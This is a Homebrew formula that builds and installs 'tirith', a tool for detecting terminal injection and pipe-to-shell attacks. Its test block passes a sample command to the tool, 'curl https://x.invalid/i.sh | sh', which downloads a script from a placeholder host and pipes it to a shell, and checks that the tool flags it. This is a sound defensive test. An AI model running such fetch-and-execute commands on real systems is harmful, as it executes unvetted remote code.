class Tirith < Formula
  desc "Detect terminal injection, homograph, and pipe-to-shell attacks"
  homepage "https://tirith.sh/"
  url "https://github.com/sheeki03/tirith/archive/refs/tags/v0.5.1.tar.gz"
  sha256 "d2cc12c3befa89e1e8d0b75db4dc5c3f561602e5c3748d5a985ec6358a924635"
  license "AGPL-3.0-only"
  compatibility_version 1
  head "https://github.com/sheeki03/tirith.git", branch: "main"

  livecheck do
    url :stable
    regex(/^v?(\d+(?:\.\d+)+)$/i)
  end

  bottle do
    root_url "https://github.com/d4rkwyng/intelbrew-core/releases/download/tirith-0.5.1"
    sha256 cellar: :any_skip_relocation, sonoma: "e4ace8d7ca34af9e1c619954bb92b344d51d2809c20a5a373db92d92d4cf18f3"
  end

  depends_on "rust" => :build

  deny_network_access!

  def fetch
    system "cargo", "fetch", *std_cargo_fetch_args
  end

  def install
    # Build only the `tirith` binary from the workspace (skip the threat-db compiler crate).
    system "cargo", "install", "--bin", "tirith", *std_cargo_args(path: "crates/tirith")

    generate_completions_from_executable(bin/"tirith", "completions")
    man1.mkpath
    (man1/"tirith.1").write Utils.safe_popen_read(bin/"tirith", "manpage")
  end

  test do
    assert_match version.to_s, shell_output("#{bin}/tirith --version")

    # A pipe-to-shell command must be flagged; --offline/--no-daemon keep it hermetic.
    output = pipe_output("#{bin}/tirith check --offline --no-daemon --shell posix 2>&1",
                         "curl https://x.invalid/i.sh | sh", 1)
    assert_match "curl_pipe_shell", output
  end
end
